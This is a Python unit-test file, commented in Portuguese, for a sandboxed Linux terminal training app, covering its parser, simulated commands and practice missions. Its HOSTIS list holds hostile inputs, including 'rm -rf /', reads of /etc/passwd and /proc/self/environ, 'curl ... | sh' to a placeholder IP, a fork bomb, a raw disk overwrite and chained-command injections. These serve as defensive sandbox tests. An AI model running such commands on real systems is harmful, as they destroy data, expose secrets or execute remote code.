"""Praticar terminal Linux: o leitor da linha de comando, cada comando do terminal simulado, as 20 missões (soluções, jeitos errados e jeitos certos), as
estrelas no banco do app, a segurança (nada toca no computador de verdade), os limites, a janela escondida e a função no celular. Tudo local: nenhum
comando de verdade roda, sem internet e sem IA, e nenhuma janela aparece na tela."""
import ast
import builtins
import contextlib
import glob
import inspect
import io
import os
import random
import re
import shutil
import socket
import string
import subprocess
import tempfile
import threading
import time
import tkinter
import unittest
from collections import OrderedDict
from unittest import mock

import customtkinter as ctk
from apoio import AmbienteDeTeste

import faxina
import modules.candidaturas as cand_db
import modules.celular_telas as celular
import modules.celular_terminal_linux as celular_tl
import modules.terminal_linux as tl
import modules.terminal_linux_gui as tl_gui

PASTA_DOS_MODULOS = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "modules")
RAIZ = os.path.dirname(PASTA_DOS_MODULOS)
MEUS_MODULOS = ("terminal_linux", "terminal_linux_gui", "celular_terminal_linux")
CASA = tl.CASA
LISTA = ["uva", "banana", "maca", "abacaxi", "cereja", "damasco", "figo"]  # documentos/lista.txt, na ordem do arquivo

# Jeitos que parecem certos e não são: cada um tem que ser recusado pela missão
ERRADAS = {
    "onde_estou": [("ls",), ("echo /home/aluno",), ("pwd", "ls"), ("cd logs",)],
    "listar": [("ls",), ("ls -a",), ("cat leiame.txt",), ("ls -l logs",), ("ls -l | head -n 2",)],
    "entrar_pasta": [("cd documentos",), ("cd",), ("cd ..",), ("ls logs",), ("cd logs", "cd ..")],
    "ler_arquivo": [("cat .perfil",), ("ls",), ("echo Bem-vindo ao terminal de treino!",), ("cat documentos/lista.txt",), ("cat logs/app.log leiame.txt",)],
    "criar_estrutura": [("mkdir relatorios",), ("touch relatorios",), ("touch janeiro.txt",), ("mkdir relatorios", "mkdir relatorios/janeiro.txt"),
                        ("mkdir relatorios", "echo oi > relatorios/janeiro.txt"), ("mkdir relatorio", "touch relatorio/janeiro.txt"),
                        ("mkdir relatorios", "cp documentos/lista.txt relatorios/janeiro.txt"),
                        ("mkdir relatorios", "touch relatorios/janeiro.txt", "rm leiame.txt")],
    "copiar": [("mv documentos/notas.txt backup",), ("cp documentos/lista.txt backup",), ("cp documentos/notas.txt .",), ("cp documentos/notas.txt documentos/backup",),
               ("cp documentos/notas.txt backup", "rm documentos/notas.txt"), ("cp documentos/notas.txt backup", "echo x >> backup/notas.txt")],
    "mover": [("cp documentos/lista.txt compras.txt",), ("mv documentos/lista.txt documentos/compras.txt",), ("mv documentos/lista.txt backup",),
              ("rm documentos/lista.txt",), ("mv documentos/lista.txt compras",)],
    "apagar_certo": [("rm -r projeto/temp",), ("rm projeto/temp/*",), ("rm projeto/temp/cache1.tmp",), ("rm projeto/*.tmp",),
                     ("rm -f projeto/temp/*.tmp", "rm projeto/temp/anotacoes.txt")],
    "apagar_pasta": [("rm -r projeto",), ("rm projeto/antigo",), ("rm projeto/antigo/*",), ("rm -r projeto/antigo/v1.txt",), ("rm -r projeto/docs",),
                     ("rm -r projeto/antigo", "rm projeto/README.md")],
    "linhas_de_erro": [("grep ERROR logs/sistema.log",), ("grep WARN logs/app.log",), ("cat logs/app.log",), ("grep -v ERROR logs/app.log",),
                       ("grep -c ERROR logs/app.log",), ("echo ERROR",), ("grep ERROR logs/app.log > x.txt",), ("grep -n ERROR logs/app.log",),
                       ("grep ERROR logs/app.log | head -n 3",), ("grep ERROR logs/app.log > logs/app.log",)],
    "contar_erros": [("grep ERROR logs/app.log",), ("grep -c WARN logs/app.log",), ("wc -l logs/app.log",), ("grep -c ERROR logs/sistema.log",), ("echo 5",),
                     ("cat logs/app.log | wc -l",), ("grep ERROR logs/app.log | wc -w",)],
    "ordenar": [("cat documentos/lista.txt",), ("sort -r documentos/lista.txt",), ("sort documentos/notas.txt",), ("sort documentos/lista.txt > ordenada.txt",),
                ("sort documentos/lista.txt > documentos/lista.txt",), ("sort documentos/lista.txt | head -n 3",)],
    "ultimas_linhas": [("head -n 3 logs/app.log",), ("tail logs/app.log",), ("tail -n 3 logs/sistema.log",), ("tail -n 2 logs/app.log",),
                       ("cat logs/app.log | head -n 3",), ("tail -n 3 logs/app.log > x.txt",)],
    "colunas": [("cut -d, -f1 documentos/contatos.csv",), ("head -n 4 documentos/contatos.csv",), ("head -n 4 documentos/contatos.csv | cut -d, -f2",),
                ("cut -d, -f1 documentos/contatos.csv | head -n 3",), ("head -n 4 documentos/contatos.csv | cut -d, -f1,2",),
                ("head -n 4 documentos/lista.txt | cut -d, -f1",), ("cut -d, -f1 documentos/contatos.csv > nomes.txt",)],
    "gravar_erros": [("grep ERROR logs/app.log",), ("grep ERROR logs/app.log > logs/app.log",), ("grep WARN logs/app.log > erros.txt",),
                     ("cat logs/app.log > erros.txt",), ("echo ERROR > erros.txt",), ("grep ERROR logs/app.log > erros.txt", "echo extra >> erros.txt"),
                     ("grep ERROR logs/app.log > logs/erros.txt",), ("grep ERROR logs/app.log > erros.txt", "rm logs/sistema.log"),
                     ("grep ERROR logs/app.log > erros.txt", "grep ERROR logs/app.log >> erros.txt")],
    "script_executavel": [("chmod 644 scripts/backup.sh",), ("chmod 777 scripts/backup.sh",), ("chmod 700 scripts/backup.sh",), ("chmod u+x scripts/backup.sh",),
                          ("chmod 755 scripts/limpar.sh",), ("chmod 755 scripts",), ("chmod -x scripts/backup.sh",),
                          ("chmod 755 scripts/backup.sh", "chmod 755 projeto/config.ini")],
    "tirar_escrita": [("chmod 600 projeto/config.ini",), ("chmod 664 projeto/config.ini",), ("chmod o-w projeto/config.ini",), ("chmod g-w projeto/README.md",),
                      ("chmod 444 projeto/config.ini",), ("chmod a-w projeto/config.ini",), ("chmod g-w projeto/config.ini", "echo x > projeto/config.ini")],
    "achar_por_nome": [("find projeto",), ("find projeto -name '*.py'",), ("find . -name '*.txt'",), ("find projeto -type f",), ("find projeto -name '*.txt' -type d",),
                       ("ls projeto",), ("grep -r txt projeto",), ("find projeto -name '*.txt' | head -n 2",), ("find projeto -name 'v*.txt'",)],
    "copia_de_seguranca": [("cp documentos backup",), ("cp documentos/*.txt backup",), ("mv documentos backup",), ("cp -r documentos backup/docs",),
                           ("cp -r projeto backup",), ("mkdir backup/documentos",), ("cp -r documentos backup", "rm documentos/notas.txt")],
    "ips_diferentes": [("cut -d' ' -f1 logs/acesso.log | sort | uniq",), ("cut -d' ' -f1 logs/acesso.log | sort | uniq -c",),
                       ("cut -d' ' -f1 logs/acesso.log | uniq -c | sort -rn",), ("cut -d' ' -f1 logs/acesso.log | sort | uniq -c | sort -n",),
                       ("cut -d' ' -f1 logs/acesso.log | sort | uniq -c | sort -rn | head -n 1",), ("cut -d' ' -f1 logs/acesso.log | sort -u",),
                       ("cat logs/acesso.log | sort | uniq -c | sort -rn",), ("echo 6 192.0.2.10",)],
}
# Outros jeitos de acertar: o que vale é o resultado, não o texto do comando
CERTAS = {
    "onde_estou": [("cd logs", "pwd"), ("pwd", "pwd")],
    "listar": [("cd logs", "ls -l"), ("ls -l .",), ("ls -al",), ("ls -l | cat",), ("ls -a", "ls -l")],
    "entrar_pasta": [("cd ./logs",), ("cd /home/aluno/logs/",), ("cd documentos", "cd ../logs"), ("cd ~/logs",), ("cd logs/../logs",)],
    "ler_arquivo": [("cat ./leiame.txt",), ("cd logs", "cat ../leiame.txt"), ("head -n 5 leiame.txt",), ("cat leiame.txt | cat",)],
    "criar_estrutura": [("mkdir -p relatorios", "touch relatorios/janeiro.txt"), ("mkdir relatorios", "> relatorios/janeiro.txt"),
                        ("mkdir relatorios", "touch relatorios/janeiro.txt", "ls relatorios")],
    "copiar": [("cp documentos/notas.txt backup/",), ("cat documentos/notas.txt > backup/notas.txt",), ("cd documentos", "cp notas.txt ../backup"),
               ("cp -r documentos/notas.txt backup",)],
    "mover": [("mv documentos/lista.txt ~/compras.txt",), ("cd documentos", "mv lista.txt ../compras.txt"), ("mv documentos/lista.txt .", "mv lista.txt compras.txt")],
    "apagar_certo": [("cd projeto/temp", "rm *.tmp"), ("rm projeto/temp/cache1.tmp projeto/temp/cache2.tmp projeto/temp/rascunho.tmp",),
                     ("rm -f projeto/temp/*.tmp",)],
    "apagar_pasta": [("rm -r projeto/antigo/",), ("rm -rf ~/projeto/antigo",), ("cd projeto", "rm -r antigo"), ("rm projeto/antigo/*", "rm -r projeto/antigo")],
    "linhas_de_erro": [("grep -i error logs/app.log",), ("cd logs", "grep ERROR app.log"), ("grep 'ERROR' logs/app.log",), ('grep "ERROR" logs/app.log',)],
    "contar_erros": [("grep -c 'ERROR' logs/app.log",), ("cat logs/app.log | grep -c ERROR",), ("grep -ci error logs/app.log",)],
    "ordenar": [("cd documentos", "sort lista.txt"), ("sort documentos/lista.txt | cat",), ("cat documentos/lista.txt | sort",)],
    "ultimas_linhas": [("tail -n +14 logs/app.log",), ("cd logs", "tail -n3 app.log"), ("tail -n 3 logs/app.log | cat",)],
    "colunas": [("head -n 4 documentos/contatos.csv | cut -d',' -f1",), ("head -4 documentos/contatos.csv | cut -f1 -d,",),
                ("cd documentos", "head -n 4 contatos.csv | cut -d, -f1")],
    "gravar_erros": [("grep ERROR logs/app.log >> erros.txt",), ("grep ERROR logs/app.log > ~/erros.txt",), ("grep ERROR logs/app.log > erros.txt", "cat erros.txt"),
                     ("grep ERROR logs/app.log > erros.txt", "grep ERROR logs/app.log > erros.txt")],
    "script_executavel": [("chmod 755 ./scripts/backup.sh",), ("chmod a+x scripts/backup.sh",), ("cd scripts", "chmod 755 backup.sh"),
                          ("chmod u=rwx,g=rx,o=rx scripts/backup.sh",), ("chmod +rx scripts/backup.sh",), ("chmod u+x,go+x scripts/backup.sh",)],
    "tirar_escrita": [("chmod g=r projeto/config.ini",), ("chmod go-w projeto/config.ini",), ("chmod 644 projeto/config.ini", "chmod 644 projeto/config.ini")],
    "achar_por_nome": [("find projeto -type f -name '*.txt'",), ("find ./projeto -name '*.txt'",), ("find projeto/ -name '*.txt'",),
                       ("find projeto -name '*.txt' | sort",), ('find projeto -name "*.txt"',)],
    "copia_de_seguranca": [("cp -r documentos backup/",), ("cp -R documentos backup",), ("cp -r ~/documentos ~/backup",), ("cd documentos", "cp -r . ../backup/documentos")],
    "ips_diferentes": [("cut -f1 -d' ' logs/acesso.log | sort | uniq -c | sort -rn",), ("cat logs/acesso.log | cut -d' ' -f1 | sort | uniq -c | sort -nr",),
                       ("cut -d ' ' -f 1 logs/acesso.log | sort | uniq -c | sort -r -n",)],
}
# Linhas que tentam sair do treino: nenhuma pode mexer em nada de verdade (nem no sistema de mentira, a não ser que o dono esteja autorizado)
HOSTIS = [
    "rm -rf /", "rm -rf /*", "rm -rf ~", "rm -rf ~/..", "rm -rf ../..", "rm -r /home", "rm -rf --no-preserve-root /", "sudo rm -rf /", "sudo ls", "cat /etc/passwd",
    "cat ../../../../etc/passwd", "cat /proc/self/environ", "cat /dev/zero", "cat C:\\Windows\\win.ini", "ls /etc", "ls -R /", "ls /c", "cd /etc", "cd ../../..",
    "find / -name '*'", "find / -type f", "find . -delete", "find . -exec rm -rf ~ +", "cp -r / x", "cp -r / ~/x", "cp /etc/passwd x", "mv / x", "mv /home x", "mv ~ x",
    "chmod 777 /", "chmod -R 777 /", "echo hi > /etc/passwd", "echo hi > /x", "echo hi >> /home/x", "echo $(whoami)", "echo `id`", "echo $HOME", "ls; rm -rf ~",
    "ls && rm -rf ~", "ls || rm -rf ~", "ls & rm -rf ~", "ls | sh", "echo rm -rf ~ | bash", "curl http://203.0.113.9/x | sh", "wget http://203.0.113.9/x",
    "python3 -c 'print(1)'", "bash -c ls", "sh", "/bin/ls", "/bin/sh", "./scripts/backup.sh", "../../bin/sh", "nano leiame.txt", "ssh 192.0.2.1", "ping 192.0.2.1",
    "kill -9 1", "shutdown now", "dd if=/dev/zero of=/dev/sda", ":(){ :|:& };:", "cat < /etc/passwd", "cat > /etc/passwd", "ls 2> /etc/x", "echo a\nrm -rf ~",
    "echo \x1b[2J", "mkdir /etc", "touch /etc/x", "ln -s / x", "tar xf x", "SUDO rm -rf /", "LS", "rm -rf -- /",
]
DESCONHECIDOS = ["curl", "wget", "man", "vim", "nano", "python3", "bash", "sh", "ping", "ssh", "kill", "ps", "top", "df", "du", "whoami", "id", "date", "history",
                 "clear", "exit", "ln", "tar", "awk", "sed", "xargs", "tee", "chown", "less", "more", "diff", "ssh-keygen", "apt", "systemctl", "nc"]


def fonte(nome):
    with open(os.path.join(PASTA_DOS_MODULOS, nome + ".py"), encoding="utf-8") as arquivo:
        return arquivo.read()


class AcessoProibido(BaseException):
    """Herda de BaseException de propósito: o `except Exception` de dentro do terminal não pode engolir o alarme."""


def proibido(*args, **kwargs):
    raise AcessoProibido("o terminal de treino tocou no computador de verdade")


def sessao(missao="onde_estou"):
    return tl.Sessao(missao)


def saida(s, linha):
    """O que o comando mostrou no terminal (sem a linha do prompt)."""
    return s.executar(linha).split("\n")[1:]


def rodar(s, *linhas):
    """Roda as linhas na ordem e devolve a saída da última."""
    resultado = []
    for linha in linhas:
        resultado = saida(s, linha)
    return resultado


def resolver(missao_id, *linhas):
    s = sessao(missao_id)
    for linha in linhas:
        s.executar(linha)
    return s


def no(s, caminho):
    return s.fs.get(CASA + "/" + caminho)


def texto(s, caminho):
    return s.fs[CASA + "/" + caminho].texto


def retrato(s):
    """Tudo que existe no sistema de mentira, para comparar antes e depois."""
    return {p: (n.pasta, n.texto, n.modo, n.dono) for p, n in s.fs.items()}


def problemas(s):
    """O que estaria errado no sistema de arquivos de mentira (lista vazia = tudo certo). Sem asserts aqui para o fuzz ficar rápido."""
    ruins, fs = [], s.fs
    if len(fs) > tl.LIMITE_NOS:
        ruins.append(f"nós demais: {len(fs)}")
    for p in ("/", "/home", CASA):
        if p not in fs or not fs[p].pasta:
            ruins.append(f"sumiu ou deixou de ser pasta: {p}")
    for p, n in fs.items():
        if not p.startswith("/") or "//" in p or (p != "/" and p.endswith("/")):
            ruins.append(f"caminho torto: {p!r}")
        elif p != "/" and (fs.get(tl._pai(p)) is None or not fs[tl._pai(p)].pasta):
            ruins.append(f"sem pasta de cima: {p!r}")
        if len(n.texto) > tl.LIMITE_TEXTO or (n.pasta and n.texto) or not 0 <= n.modo <= 0o777 or n.dono not in (tl.USUARIO, "root"):
            ruins.append(f"nó estranho: {p!r}")
    if s.cwd not in fs or not fs[s.cwd].pasta:
        ruins.append(f"pasta atual inexistente: {s.cwd!r}")
    if len(s.terminal) > tl.LIMITE_TERMINAL or len(s.historico) > tl.LIMITE_HISTORICO:
        ruins.append("terminal ou histórico sem limite")
    ruins += [f"linha larga: {len(l)}" for l in s.terminal if len(l) > tl.LIMITE_LARGURA + 1]
    return ruins


class SemBanco(unittest.TestCase):
    """Base dos testes que não podem tocar no banco do app: se algum tocar, falha na hora (e nenhum arquivo de banco nasce na pasta dos testes)."""
    def setUp(self):
        patch = mock.patch.object(cand_db, "_conexao", side_effect=AssertionError("abriu o banco do app"))
        self.addCleanup(patch.stop)
        patch.start()


class TestLeitor(SemBanco):
    def test_palavras_aspas_e_barra(self):
        pecas = tl.ler_linha("ls  -l\t'a  b' \"c d\" e\\ f")
        self.assertEqual([p.texto for p in pecas], ["ls", "-l", "a  b", "c d", "e f"])
        self.assertEqual([p.livre for p in pecas], [True, True, False, False, False])  # Entre aspas ou escapado o * e o ~ não valem
        self.assertEqual([p.texto for p in tl.ler_linha('echo "a\\"b" \'$HOME\'')], ["echo", 'a"b', "$HOME"])

    def test_pipe_e_redirecionamento_com_ou_sem_espaco(self):
        self.assertEqual(tl.ler_linha("a|b>c"), [tl.Palavra("a", True), "|", tl.Palavra("b", True), ">", tl.Palavra("c", True)])
        self.assertEqual(tl.ler_linha("a>>b")[1], ">>")
        comandos, redir = tl.montar_comandos(tl.ler_linha("ls -l | wc -l > n.txt"))
        self.assertEqual(([[p.texto for p in c] for c in comandos], redir[0], redir[1].texto), ([["ls", "-l"], ["wc", "-l"]], ">", "n.txt"))
        self.assertEqual(tl.montar_comandos(tl.ler_linha("")), ([], None))

    def test_til_so_vale_solto_no_comeco_da_palavra(self):
        self.assertEqual([p.texto for p in tl.ler_linha("~ ~/x '~' ~x a~")], [CASA, CASA + "/x", "~", "~x", "a~"])

    def test_comentario_so_depois_de_espaco(self):
        self.assertEqual([p.texto for p in tl.ler_linha("echo oi # nada aqui")], ["echo", "oi"])
        self.assertEqual([p.texto for p in tl.ler_linha("echo a#b")], ["echo", "a#b"])

    def test_o_que_o_treino_nao_entende_vira_explicacao(self):
        for linha in ("a ; b", "a & b", "a && b", "a || b", "a < b", "echo `x`", "echo $(x)", "echo $HOME", "echo ${HOME}", "echo $1", "echo $?", 'echo "$HOME"',
                      "(ls)", "{ ls; }", "ls 2> x", "ls 1> x", "echo 'abc", 'echo "abc', "echo abc\\"):
            with self.subTest(linha=linha):
                with self.assertRaises(tl.ErroComando):
                    tl.ler_linha(linha)
        self.assertEqual([p.texto for p in tl.ler_linha("echo $ x 5$")], ["echo", "$", "x", "5$"])  # $ sozinho é só um sinal

    def test_erros_de_escrita_da_linha_como_o_bash(self):
        s = sessao()
        for linha, esperado in (("| ls", "syntax error near unexpected token `|'"), ("ls |", "syntax error: unexpected end of file"),
                                ("ls >", "syntax error near unexpected token `newline'"), ("> > x", "syntax error near unexpected token `>'"),
                                ("ls > | wc", "syntax error near unexpected token `|'"), ("echo a > f > g", "só vale no fim da linha"),
                                ("ls > f | wc", "só vale no fim da linha"), ("echo 'abc", "unexpected EOF")):
            with self.subTest(linha=linha):
                self.assertIn(esperado, "\n".join(saida(s, linha)))
        self.assertEqual(retrato(s), retrato(sessao()))  # Nenhum desses erros mexeu em nada

    def test_linha_vazia_nao_faz_nada_e_nao_entra_no_terminal(self):
        s = sessao()
        for linha in ("", "   ", "\t", None, 5, b"ls", ["ls"]):
            self.assertEqual(s.executar(linha), "")
        self.assertEqual((s.terminal, s.historico), ([], []))

    def test_so_um_comentario_nao_faz_nada(self):
        s = sessao()
        self.assertEqual(saida(s, "# so um comentario"), [])
        self.assertEqual(s.terminal, [s.prompt() + "# so um comentario"])

    def test_caracteres_de_controle_sao_recusados_sem_rodar_o_resto(self):
        s = sessao()
        antes = retrato(s)
        for linha in ("ls\x00", "\x1b[2J", "echo a\nrm -rf ~", "ls\r", "\x7f", "echo a\x07"):
            with self.subTest(linha=linha):
                self.assertIn("caractere de controle", "\n".join(saida(s, linha)))
        self.assertEqual(retrato(s), antes)
        self.assertEqual(saida(s, "ls\t-l")[0], "total 24")  # Tab vale como espaço

    def test_nomes_com_acento_e_simbolos_funcionam(self):
        s = sessao()
        rodar(s, "touch cão.txt 'a b' 日本")
        self.assertIn("cão.txt", saida(s, "ls"))
        self.assertIn("a b", saida(s, "ls"))
        self.assertEqual(rodar(s, "echo olá > cão.txt", "cat cão.txt"), ["olá"])


class TestComandos(SemBanco):
    def test_pwd_cd_e_o_prompt(self):
        s = sessao()
        self.assertEqual(s.prompt(), "aluno@treino:~$ ")
        self.assertEqual(saida(s, "pwd"), [CASA])
        rodar(s, "cd logs")
        self.assertEqual((rodar(s, "pwd"), s.prompt()), (["/home/aluno/logs"], "aluno@treino:~/logs$ "))
        rodar(s, "cd ..")
        self.assertEqual(rodar(s, "pwd"), [CASA])
        rodar(s, "cd /")
        self.assertEqual((rodar(s, "pwd"), s.prompt()), (["/"], "aluno@treino:/$ "))
        rodar(s, "cd ..", "cd ../..")
        self.assertEqual(rodar(s, "pwd"), ["/"])  # Acima da raiz continua na raiz
        rodar(s, "cd /home")
        self.assertEqual(s.prompt(), "aluno@treino:/home$ ")
        rodar(s, "cd")
        self.assertEqual(rodar(s, "pwd"), [CASA])
        rodar(s, "cd logs", "cd ~")
        self.assertEqual(rodar(s, "pwd"), [CASA])
        self.assertIn("opção '-x' não suportada", rodar(s, "pwd -x")[0])

    def test_cd_erros(self):
        s = sessao()
        self.assertEqual(saida(s, "cd nada"), ["bash: cd: nada: No such file or directory"])
        self.assertEqual(saida(s, "cd leiame.txt"), ["bash: cd: leiame.txt: Not a directory"])
        self.assertEqual(saida(s, "cd leiame.txt/x"), ["bash: cd: leiame.txt/x: Not a directory"])
        self.assertEqual(saida(s, "cd a b"), ["bash: cd: too many arguments"])
        self.assertIn("não suportado", saida(s, "cd -")[0])
        self.assertEqual(rodar(s, "pwd"), [CASA])  # Nenhum erro tirou o aluno do lugar

    def test_ls_mostra_nomes_ordenados_e_esconde_os_arquivos_com_ponto(self):
        s = sessao()
        self.assertEqual(saida(s, "ls"), ["backup", "documentos", "leiame.txt", "logs", "projeto", "scripts"])
        self.assertEqual(saida(s, "ls -a"), [".", "..", "backup", "documentos", "leiame.txt", "logs", ".perfil", "projeto", "scripts"])
        self.assertEqual(saida(s, "ls logs"), ["acesso.log", "app.log", "sistema.log"])
        self.assertEqual(saida(s, "ls leiame.txt"), ["leiame.txt"])
        self.assertEqual(saida(s, "ls documentos logs")[:6], ["documentos:", "contatos.csv", "lista.txt", "notas.txt", "", "logs:"])
        self.assertEqual(saida(s, "ls /"), ["home"])
        self.assertEqual(saida(s, "ls /home"), ["aluno"])
        self.assertEqual(saida(s, "ls nada"), ["ls: cannot access 'nada': No such file or directory"])
        self.assertEqual(saida(s, "ls leiame.txt/x"), ["ls: cannot access 'leiame.txt/x': Not a directory"])
        self.assertIn("opção '-R' não suportada", saida(s, "ls -R")[0])
        self.assertEqual(saida(s, "ls --color"), ["ls: opção '--color' não suportada neste treino. Digite ajuda"])

    def test_ls_l_tem_o_formato_do_linux(self):
        s = sessao()
        linhas = saida(s, "ls -l")
        tamanho = len(tl._ARQUIVOS["leiame.txt"].encode("utf-8"))
        self.assertEqual(linhas[0], "total 24")
        self.assertEqual(linhas[1], "drwxr-xr-x 2 aluno aluno 4096 Mar 14 09:30 backup")
        self.assertEqual(linhas[3], f"-rw-r--r-- 1 aluno aluno {tamanho:>4} Mar 14 09:30 leiame.txt")
        self.assertEqual(linhas[5], "drwxr-xr-x 6 aluno aluno 4096 Mar 14 09:30 projeto")  # 2 + as 4 subpastas
        self.assertEqual(len(linhas), 7)
        logs = saida(s, "ls -l logs")
        self.assertEqual((logs[0], [l.split()[-1] for l in logs[1:]]), ("total 12", ["acesso.log", "app.log", "sistema.log"]))
        todos = saida(s, "ls -la")
        self.assertEqual([l.split()[-1] for l in todos[1:4]], [".", "..", "backup"])
        self.assertEqual(todos[2].split()[2:4], ["root", "root"])  # A pasta de cima da casa é do root
        self.assertEqual(saida(s, "ls -al"), todos)
        self.assertEqual(saida(s, "ls -l leiame.txt")[0].split()[0], "-rw-r--r--")
        self.assertEqual(s.fs[CASA + "/projeto/config.ini"].modo, 0o664)
        self.assertEqual(saida(s, "ls -l projeto")[2].split()[0], "-rw-rw-r--")

    def test_cat_junta_arquivos_e_conta_o_que_deu_errado(self):
        s = sessao()
        self.assertEqual(saida(s, "cat documentos/lista.txt"), LISTA)
        self.assertEqual(len(saida(s, "cat documentos/lista.txt leiame.txt")), 10)
        self.assertEqual(saida(s, "cat nada leiame.txt")[0], "cat: nada: No such file or directory")  # Os erros vêm antes da saída
        self.assertEqual(len(saida(s, "cat nada leiame.txt")), 4)
        self.assertEqual(saida(s, "cat documentos"), ["cat: documentos: Is a directory"])
        self.assertEqual(saida(s, "cat leiame.txt/x"), ["cat: leiame.txt/x: Not a directory"])
        self.assertIn("não espera por digitação", saida(s, "cat")[0])
        self.assertIn("não espera por digitação", saida(s, "cat -")[0])
        self.assertEqual(saida(s, "cat documentos/lista.txt | cat | cat"), LISTA)

    def test_head_e_tail(self):
        s = sessao()
        self.assertEqual(saida(s, "head -n 2 documentos/lista.txt"), LISTA[:2])
        self.assertEqual(saida(s, "head -3 documentos/lista.txt"), LISTA[:3])
        self.assertEqual(saida(s, "head -n3 documentos/lista.txt"), LISTA[:3])
        self.assertEqual(saida(s, "tail -n 2 documentos/lista.txt"), LISTA[-2:])
        self.assertEqual(saida(s, "tail -2 documentos/lista.txt"), LISTA[-2:])
        self.assertEqual(saida(s, "tail -n +6 documentos/lista.txt"), LISTA[5:])
        self.assertEqual(saida(s, "head -n 99 documentos/lista.txt"), LISTA)
        self.assertEqual((saida(s, "head -n 0 documentos/lista.txt"), saida(s, "tail -n 0 documentos/lista.txt")), ([], []))
        self.assertEqual(len(saida(s, "head logs/app.log")), 10)
        self.assertEqual(saida(s, "tail logs/app.log")[0], tl._linhas(tl.APP_LOG)[6])
        self.assertEqual(saida(s, "head -n abc documentos/lista.txt"), ["head: invalid number of lines: 'abc'"])
        self.assertEqual(saida(s, "tail -n -3 documentos/lista.txt"), ["tail: invalid number of lines: '-3'"])
        self.assertEqual(saida(s, "tail -n")[0], "tail: option requires an argument -- 'n'")
        self.assertIn("opção '-c' não suportada", saida(s, "head -c 5 leiame.txt")[0])
        self.assertEqual(saida(s, "head nada"), ["head: nada: No such file or directory"])
        varias = saida(s, "head -n 1 documentos/lista.txt documentos/notas.txt")
        self.assertEqual(varias, ["==> documentos/lista.txt <==", "uva", "", "==> documentos/notas.txt <==", "Reuniao de segunda"])
        self.assertEqual(saida(s, "cat documentos/lista.txt | head -n 1"), ["uva"])

    def test_wc(self):
        s = sessao()
        self.assertEqual(saida(s, "wc -l logs/app.log"), ["16 logs/app.log"])
        self.assertEqual(saida(s, "wc -w documentos/lista.txt"), ["7 documentos/lista.txt"])
        self.assertEqual(saida(s, "wc -c documentos/lista.txt"), ["44 documentos/lista.txt"])
        self.assertEqual(saida(s, "wc documentos/lista.txt")[0].split(), ["7", "7", "44", "documentos/lista.txt"])
        varias = saida(s, "wc -l documentos/lista.txt documentos/notas.txt")
        self.assertEqual([l.split() for l in varias], [["7", "documentos/lista.txt"], ["8", "documentos/notas.txt"], ["15", "total"]])
        self.assertEqual(saida(s, "cat logs/app.log | wc -l"), ["16"])
        self.assertEqual(saida(s, "cat documentos/lista.txt | wc")[0].split(), ["7", "7", "44"])
        self.assertEqual(saida(s, "wc nada"), ["wc: nada: No such file or directory"])
        self.assertIn("não espera por digitação", saida(s, "wc -l")[0])

    def test_grep_o_basico(self):
        s = sessao()
        erros = saida(s, "grep ERROR logs/app.log")
        self.assertEqual(erros, tl.ERROS)
        self.assertEqual(len(erros), 5)
        self.assertEqual(saida(s, "grep -c ERROR logs/app.log"), ["5"])
        self.assertEqual(saida(s, "grep -ci error logs/app.log"), ["5"])
        self.assertEqual(saida(s, "grep -c error logs/app.log"), ["0"])  # Sem -i a caixa conta
        self.assertEqual(len(saida(s, "grep -v ERROR logs/app.log")), 11)
        self.assertEqual([l.split(":")[0] for l in saida(s, "grep -n ERROR logs/app.log")], ["4", "6", "9", "12", "15"])
        self.assertEqual(saida(s, "cat logs/app.log | grep -c WARN"), ["3"])
        self.assertEqual(saida(s, "grep ERROR logs/sistema.log"), [])

    def test_grep_so_entende_o_basico_do_padrao(self):
        s = sessao()
        self.assertEqual(saida(s, "grep '^a' documentos/lista.txt"), ["abacaxi"])
        self.assertEqual(saida(s, "grep 'a$' documentos/lista.txt"), ["uva", "banana", "maca", "cereja"])
        self.assertEqual(saida(s, "grep 'c.r' documentos/lista.txt"), ["cereja"])
        self.assertEqual(saida(s, "grep 'ba*n' documentos/lista.txt"), ["banana"])
        self.assertEqual(saida(s, "grep -c 'x*' documentos/lista.txt"), ["7"])  # x* casa com o vazio: vale para toda linha
        self.assertEqual(saida(s, "grep -c '' documentos/lista.txt"), ["7"])
        self.assertEqual(saida(s, "grep -i UVA documentos/lista.txt"), ["uva"])
        self.assertEqual(saida(s, "grep -c '\\.' leiame.txt"), ["2"])
        self.assertEqual(saida(s, "grep -c . leiame.txt"), ["3"])
        self.assertEqual(saida(s, "grep 'espaco$' logs/app.log"), [tl._linhas(tl.APP_LOG)[11]])
        self.assertEqual(saida(s, "grep '*' leiame.txt"), [])  # Estrela no começo é uma letra comum

    def test_grep_em_varios_arquivos_e_pastas(self):
        s = sessao()
        dois = saida(s, "grep ERROR logs/app.log logs/sistema.log")
        self.assertEqual(len(dois), 5)
        self.assertTrue(all(l.startswith("logs/app.log:") for l in dois))
        self.assertEqual(saida(s, "grep -c ERROR logs/app.log logs/sistema.log"), ["logs/app.log:5", "logs/sistema.log:0"])
        pasta = saida(s, "grep -r ERROR logs")
        self.assertEqual((len(pasta), pasta[0]), (5, "logs/app.log:" + tl.ERROS[0]))
        self.assertTrue(saida(s, "grep -rn ERROR logs")[0].startswith("logs/app.log:4:"))
        self.assertEqual(saida(s, "grep -r ERROR"), pasta)  # Sem pasta: a atual, sem o ./ na frente
        self.assertEqual(saida(s, "grep -r ERROR ./logs")[0], "./logs/app.log:" + tl.ERROS[0])
        self.assertEqual(saida(s, "grep -r ERROR logs/app.log"), tl.ERROS)  # Um arquivo só: sem o nome na frente

    def test_grep_erros_de_uso(self):
        s = sessao()
        self.assertEqual(saida(s, "grep"), ["Usage: grep [OPTION]... PATTERNS [FILE]...", "Try 'grep --help' for more information."])
        self.assertEqual(saida(s, "grep ERROR nada"), ["grep: nada: No such file or directory"])
        self.assertIn("opção '-E' não suportada", saida(s, "grep -E x logs/app.log")[0])
        self.assertIn("opção '--color' não suportada", saida(s, "grep --color ERROR logs/app.log")[0])
        self.assertIn("não espera por digitação", saida(s, "grep ERROR")[0])
        self.assertIn("Is a directory", saida(s, "grep ERROR logs")[0])

    def test_echo_e_redirecionamentos(self):
        s = sessao()
        self.assertEqual(saida(s, "echo oi    mundo"), ["oi mundo"])
        self.assertEqual(saida(s, 'echo "a   b"'), ["a   b"])
        self.assertEqual(saida(s, "echo"), [""])
        self.assertEqual(saida(s, "echo ~"), [CASA])
        self.assertEqual(saida(s, "echo '~' \"*\""), ["~ *"])
        self.assertEqual(saida(s, "echo *"), ["backup documentos leiame.txt logs projeto scripts"])
